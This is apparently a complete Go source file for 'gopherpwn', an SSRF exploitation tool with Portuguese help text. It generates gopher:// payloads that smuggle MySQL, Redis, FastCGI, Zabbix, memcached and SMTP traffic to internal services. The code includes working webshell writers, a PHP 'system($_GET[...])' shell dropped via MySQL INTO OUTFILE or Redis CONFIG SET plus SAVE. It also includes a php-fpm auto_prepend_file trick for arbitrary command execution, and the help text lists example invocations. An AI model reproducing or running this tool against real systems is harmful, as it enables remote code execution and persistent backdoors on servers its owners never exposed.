package main

import (
	"bufio"
	"encoding/binary"
	"encoding/json"
	"flag"
	"fmt"
	"os"
	"strings"
	"time"
)

const versao = "1.0"

var (
	usaJSON bool
	saida   = bufio.NewWriter(os.Stdout)
)

func main() {
	if len(os.Args) < 2 {
		uso()
		os.Exit(2)
	}
	proto := os.Args[1]
	if proto == "-h" || proto == "--help" {
		uso()
		os.Exit(0)
	}

	fs := flag.NewFlagSet(proto, flag.ContinueOnError)
	fs.SetOutput(os.Stderr)
	var (
		host     = fs.String("host", "127.0.0.1", "host do serviço interno (o alvo da SSRF)")
		port     = fs.Int("port", portPadrao(proto), "porta do serviço interno")
		user     = fs.String("user", "root", "usuário (mysql)")
		pass     = fs.String("pass", "", "senha (mysql; vazio para skip-grant-tables)")
		db       = fs.String("db", "", "database inicial (mysql, opcional)")
		query    = fs.String("query", "", "consulta SQL (mysql) ou comando cru")
		cmds     = fs.String("cmds", "", "comandos Redis separados por ';' (ex.: \"set x 1;save\")")
		outfile  = fs.String("outfile", "", "atalho: escreve uma webshell PHP no caminho dado")
		shellVar = fs.String("shell-var", "c", "nome do parâmetro GET da webshell (-outfile)")
		fcgiFile = fs.String("fcgi-file", "/var/www/html/index.php", "SCRIPT_FILENAME (fastcgi)")
		fcgiCmd  = fs.String("fcgi-cmd", "", "comando a executar via fastcgi (usa auto_prepend/php)")
		smtpFrom = fs.String("smtp-from", "attacker@evil.tld", "MAIL FROM (smtp)")
		smtpTo   = fs.String("smtp-to", "victim@internal", "RCPT TO (smtp)")
		smtpData = fs.String("smtp-data", "Subject: gopherpwn\r\n\r\ncorpo de teste", "corpo do DATA (smtp), com cabeçalhos")
		raw      = fs.Bool("raw", false, "imprime os bytes crus (hex) em vez do gopher://")
		once     = fs.Bool("single-encode", false, "URL-encoda só uma vez (para colar direto no navegador/param já-decodificado)")
		jsonF    = fs.Bool("json", false, "emite NDJSON (../EVENTOS.md)")
	)
	if err := fs.Parse(os.Args[2:]); err != nil {
		os.Exit(2)
	}
	usaJSON = *jsonF
	defer saida.Flush()

	inicio := time.Now()
	emiteBegin()

	var pacote []byte

	switch proto {
	case "mysql":
		q := *query
		if *outfile != "" {
			q = fmt.Sprintf("SELECT \"<?php system($_GET['%s']); ?>\" INTO OUTFILE '%s'", *shellVar, *outfile)
		}
		if q == "" {
			morre(inicio, "mysql exige -query ou -outfile")
		}
		pacote = construirMySQL(*user, *pass, *db, q)
	case "redis":
		c := *cmds
		if *outfile != "" {
			c = redisWebshell(*outfile, *shellVar)
		}
		if c == "" {
			morre(inicio, "redis exige -cmds ou -outfile")
		}
		pacote = construirRedis(separaComandos(c))
	case "fastcgi", "fcgi":
		if *fcgiCmd == "" {
			morre(inicio, "fastcgi exige -fcgi-cmd")
		}
		pacote = construirFastCGI(*fcgiFile, *fcgiCmd)
	case "zabbix":
		if *query == "" {
			morre(inicio, "zabbix exige -query (ex.: -query 'system.run[id]')")
		}
		pacote = construirZabbix(*query)
	case "memcached", "memcache":
		c := *cmds
		if c == "" {
			morre(inicio, "memcached exige -cmds (ex.: \"set k 0 0 3\\r\\nabc\")")
		}
		pacote = construirMemcached(separaComandos(c))
	case "smtp":
		pacote = construirSMTP(*smtpFrom, *smtpTo, *smtpData)
	default:
		morre(inicio, "protocolo desconhecido: %q (use mysql|redis|fastcgi|smtp|memcached|zabbix)", proto)
	}

	if *raw {
		humano("%x\n", pacote)
	} else {
		u := gopherURL(*host, *port, pacote, *once)
		humano("%s\n", u)
		emite(map[string]any{"kind": "payload", "proto": proto, "host": *host, "port": *port, "url": u, "bytes": len(pacote)})
	}
	emiteEnd(inicio, true, nil)
}

func portPadrao(proto string) int {
	switch proto {
	case "smtp":
		return 25
	case "mysql":
		return 3306
	case "redis":
		return 6379
	case "fastcgi", "fcgi":
		return 9000
	case "zabbix":
		return 10050
	case "memcached", "memcache":
		return 11211
	}
	return 0
}

func construirMySQL(user, pass, db, query string) []byte {
	const (
		clientLongPassword    = 0x00000001
		clientFoundRows       = 0x00000002
		clientLongFlag        = 0x00000004
		clientConnectWithDB   = 0x00000008
		clientProtocol41      = 0x00000200
		clientTransactions    = 0x00002000
		clientSecureConn      = 0x00008000
		clientMultiStatements = 0x00010000
		clientMultiResults    = 0x00020000
		clientPluginAuth      = 0x00080000
	)
	caps := clientLongPassword | clientFoundRows | clientLongFlag | clientProtocol41 |
		clientTransactions | clientSecureConn | clientMultiStatements | clientMultiResults | clientPluginAuth
	if db != "" {
		caps |= clientConnectWithDB
	}

	var body []byte
	body = binary.LittleEndian.AppendUint32(body, uint32(caps))
	body = binary.LittleEndian.AppendUint32(body, 0x01000000)
	body = append(body, 0x21)
	body = append(body, make([]byte, 23)...)
	body = append(body, []byte(user)...)
	body = append(body, 0x00)
	body = append(body, 0x00)
	if db != "" {
		body = append(body, []byte(db)...)
		body = append(body, 0x00)
	}
	body = append(body, []byte("mysql_native_password")...)
	body = append(body, 0x00)

	out := comPacote(body, 1)

	q := append([]byte{0x03}, []byte(query)...)
	out = append(out, comPacote(q, 0)...)
	return out
}

func comPacote(body []byte, seq byte) []byte {
	h := make([]byte, 4)
	h[0] = byte(len(body))
	h[1] = byte(len(body) >> 8)
	h[2] = byte(len(body) >> 16)
	h[3] = seq
	return append(h, body...)
}

func construirRedis(cmds []string) []byte {
	var out []byte
	emit := func(args []string) {
		out = append(out, []byte(fmt.Sprintf("*%d\r\n", len(args)))...)
		for _, a := range args {
			out = append(out, []byte(fmt.Sprintf("$%d\r\n", len(a)))...)
			out = append(out, []byte(a)...)
			out = append(out, '\r', '\n')
		}
	}
	for _, c := range cmds {
		c = strings.TrimSpace(c)
		if c == "" {
			continue
		}
		if args := tokeniza(c); len(args) > 0 {
			emit(args)
		}
	}
	emit([]string{"quit"})
	return out
}

func separaComandos(s string) []string {
	var out []string
	var cur strings.Builder
	emAspas := false
	for i := 0; i < len(s); i++ {
		c := s[i]
		switch {
		case c == '"':
			emAspas = !emAspas
			cur.WriteByte(c)
		case c == '\\' && i+1 < len(s):
			cur.WriteByte(c)
			i++
			cur.WriteByte(s[i])
		case c == ';' && !emAspas:
			out = append(out, cur.String())
			cur.Reset()
		default:
			cur.WriteByte(c)
		}
	}
	if strings.TrimSpace(cur.String()) != "" {
		out = append(out, cur.String())
	}
	return out
}

func tokeniza(s string) []string {
	var args []string
	var cur strings.Builder
	emAspas, temToken := false, false
	for i := 0; i < len(s); i++ {
		c := s[i]
		switch {
		case c == '"':
			emAspas = !emAspas
			temToken = true
		case c == '\\' && i+1 < len(s):
			i++
			switch s[i] {
			case 'n':
				cur.WriteByte('\n')
			case 'r':
				cur.WriteByte('\r')
			case 't':
				cur.WriteByte('\t')
			default:
				cur.WriteByte(s[i])
			}
			temToken = true
		case c == ' ' && !emAspas:
			if temToken {
				args = append(args, cur.String())
				cur.Reset()
				temToken = false
			}
		default:
			cur.WriteByte(c)
			temToken = true
		}
	}
	if temToken {
		args = append(args, cur.String())
	}
	return args
}

func redisWebshell(caminho, shellVar string) string {
	dir, file := ".", caminho
	if i := strings.LastIndex(caminho, "/"); i >= 0 {
		dir = caminho[:i]
		file = caminho[i+1:]
	}
	shell := fmt.Sprintf("\"\\n\\n<?php system($_GET[%s]); ?>\\n\\n\"", shellVar)
	return strings.Join([]string{
		"config set dir " + dir,
		"config set dbfilename " + file,
		"set pwn " + shell,
		"save",
	}, ";")
}

func construirFastCGI(scriptFile, comando string) []byte {
	code := fmt.Sprintf("<?php system('%s'); die(); ?>", strings.ReplaceAll(comando, "'", "\\'"))
	params := map[string]string{
		"GATEWAY_INTERFACE": "FastCGI/1.0",
		"REQUEST_METHOD":    "POST",
		"SCRIPT_FILENAME":   scriptFile,
		"SCRIPT_NAME":       scriptFile,
		"REQUEST_URI":       scriptFile,
		"DOCUMENT_URI":      scriptFile,
		"SERVER_SOFTWARE":   "gopherpwn/1.0",
		"REMOTE_ADDR":       "127.0.0.1",
		"SERVER_PROTOCOL":   "HTTP/1.1",
		"CONTENT_TYPE":      "application/text",
		"CONTENT_LENGTH":    fmt.Sprintf("%d", len(code)),
		"PHP_VALUE":         "auto_prepend_file = php://input\nallow_url_include = On",
	}

	const reqID = 1
	var out []byte
	begin := []byte{0, 1, 0, 0, 0, 0, 0, 0}
	out = append(out, fcgiRecord(1, reqID, begin)...)
	var p []byte
	for k, v := range params {
		p = append(p, fcgiNameValue(k, v)...)
	}
	out = append(out, fcgiRecord(4, reqID, p)...)
	out = append(out, fcgiRecord(4, reqID, nil)...)
	out = append(out, fcgiRecord(5, reqID, []byte(code))...)
	out = append(out, fcgiRecord(5, reqID, nil)...)
	return out
}

func fcgiRecord(tipo byte, reqID int, content []byte) []byte {
	h := []byte{
		1, tipo,
		byte(reqID >> 8), byte(reqID),
		byte(len(content) >> 8), byte(len(content)),
		0, 0,
	}
	return append(h, content...)
}

func fcgiNameValue(name, value string) []byte {
	var b []byte
	b = fcgiLen(b, len(name))
	b = fcgiLen(b, len(value))
	b = append(b, []byte(name)...)
	b = append(b, []byte(value)...)
	return b
}

func fcgiLen(b []byte, n int) []byte {
	if n < 128 {
		return append(b, byte(n))
	}
	return append(b, byte(n>>24)|0x80, byte(n>>16), byte(n>>8), byte(n))
}

func construirZabbix(itemKey string) []byte {
	var out []byte
	out = append(out, []byte("ZBXD")...)
	out = append(out, 0x01)
	out = binary.LittleEndian.AppendUint64(out, uint64(len(itemKey)+2))
	out = append(out, []byte(itemKey)...)
	return out
}

func construirMemcached(cmds []string) []byte {
	var b strings.Builder
	for _, c := range cmds {
		c = strings.TrimSpace(c)
		if c == "" {
			continue
		}
		c = strings.ReplaceAll(c, "\\r\\n", "\r\n")
		c = strings.ReplaceAll(c, "\\n", "\r\n")
		b.WriteString(c)
		b.WriteString("\r\n")
	}
	b.WriteString("quit\r\n")
	return []byte(b.String())
}

func gopherURL(host string, port int, payload []byte, single bool) string {
	enc1 := encodaTudo(payload)
	corpo := "gopher://" + host + fmt.Sprintf(":%d", port) + "/_" + enc1
	if single {
		return corpo
	}
	return encodaString(corpo)
}

func encodaTudo(b []byte) string {
	const hexd = "0123456789ABCDEF"
	var sb strings.Builder
	for _, c := range b {
		sb.WriteByte('%')
		sb.WriteByte(hexd[c>>4])
		sb.WriteByte(hexd[c&0x0f])
	}
	return sb.String()
}

func encodaString(s string) string {
	const hexd = "0123456789ABCDEF"
	var sb strings.Builder
	for i := 0; i < len(s); i++ {
		c := s[i]
		seguro := (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
			c == '-' || c == '_' || c == '.' || c == '~' || c == ':' || c == '/'
		if seguro {
			sb.WriteByte(c)
		} else {
			sb.WriteByte('%')
			sb.WriteByte(hexd[c>>4])
			sb.WriteByte(hexd[c&0x0f])
		}
	}
	return sb.String()
}

func humano(f string, a ...any) {
	if usaJSON {
		return
	}
	fmt.Fprintf(saida, f, a...)
}

func emite(ev map[string]any) {
	if !usaJSON {
		return
	}
	ev["tool"] = "gopherpwn"
	b, _ := json.Marshal(ev)
	saida.Write(b)
	saida.WriteByte('\n')
	saida.Flush()
}

func emiteBegin() {
	emite(map[string]any{"kind": "begin", "v": 1, "argv": os.Args[1:], "start": time.Now().UTC().Format(time.RFC3339)})
}

func emiteEnd(inicio time.Time, ok bool, err error) {
	ev := map[string]any{"kind": "end", "ok": ok, "count": 1, "dur_ms": int(time.Since(inicio).Milliseconds())}
	if err != nil {
		ev["err"] = err.Error()
		ev["count"] = 0
	}
	emite(ev)
}

func morre(inicio time.Time, f string, a ...any) {
	emiteEnd(inicio, false, fmt.Errorf(f, a...))
	saida.Flush()
	fmt.Fprintf(os.Stderr, "erro: "+f+"\n", a...)
	os.Exit(1)
}

func uso() {
	fmt.Fprintf(os.Stderr, `gopherpwn %s — gera payloads gopher:// para protocol smuggling via SSRF

USO
  gopherpwn <mysql|redis|fastcgi> [opções]

MYSQL (skip-grant-tables ou senha vazia; auth com scramble não é possível por gopher)
  -query <sql>        consulta a executar
  -outfile <caminho>  atalho: grava webshell PHP (SELECT ... INTO OUTFILE)
  -user <u>           usuário                                          (padrão: root)
  -db <nome>          database inicial                                 (opcional)

REDIS (sem auth)
  -cmds "a;b;c"       comandos Redis (inline), separados por ';'
  -outfile <caminho>  atalho: webshell via CONFIG SET dir/dbfilename + SET + SAVE

FASTCGI (php-fpm em 9000)
  -fcgi-cmd <cmd>     comando shell a executar (auto_prepend_file=php://input)
  -fcgi-file <path>   SCRIPT_FILENAME que exista           (padrão: /var/www/html/index.php)

COMUM
  -host <h>           serviço interno alvo da SSRF                     (padrão: 127.0.0.1)
  -port <n>           porta                            (padrão: 3306/6379/9000 por proto)
  -shell-var <nome>   parâmetro GET da webshell                        (padrão: c)
  -single-encode      URL-encoda só uma vez (param já será decodificado uma vez)
  -raw                imprime os bytes crus em hex (para depurar)
  -json               emite NDJSON

EXEMPLOS
  # webshell via MySQL INTO OUTFILE, colada num ?url= (encode duplo, padrão)
  gopherpwn mysql -outfile /var/www/html/gs.php
  # comando arbitrário via php-fpm
  gopherpwn fastcgi -fcgi-cmd 'id' -fcgi-file /var/www/html/index.php
  # webshell via Redis
  gopherpwn redis -outfile /var/www/html/rs.php
`, versao)
}

func construirSMTP(from, to, data string) []byte {
	var b []byte
	linha := func(s string) { b = append(b, []byte(s+"\r\n")...) }
	linha("HELO gopherpwn")
	linha("MAIL FROM:<" + from + ">")
	linha("RCPT TO:<" + to + ">")
	linha("DATA")
	b = append(b, []byte(data)...)
	b = append(b, []byte("\r\n.\r\n")...)
	linha("QUIT")
	return b
}
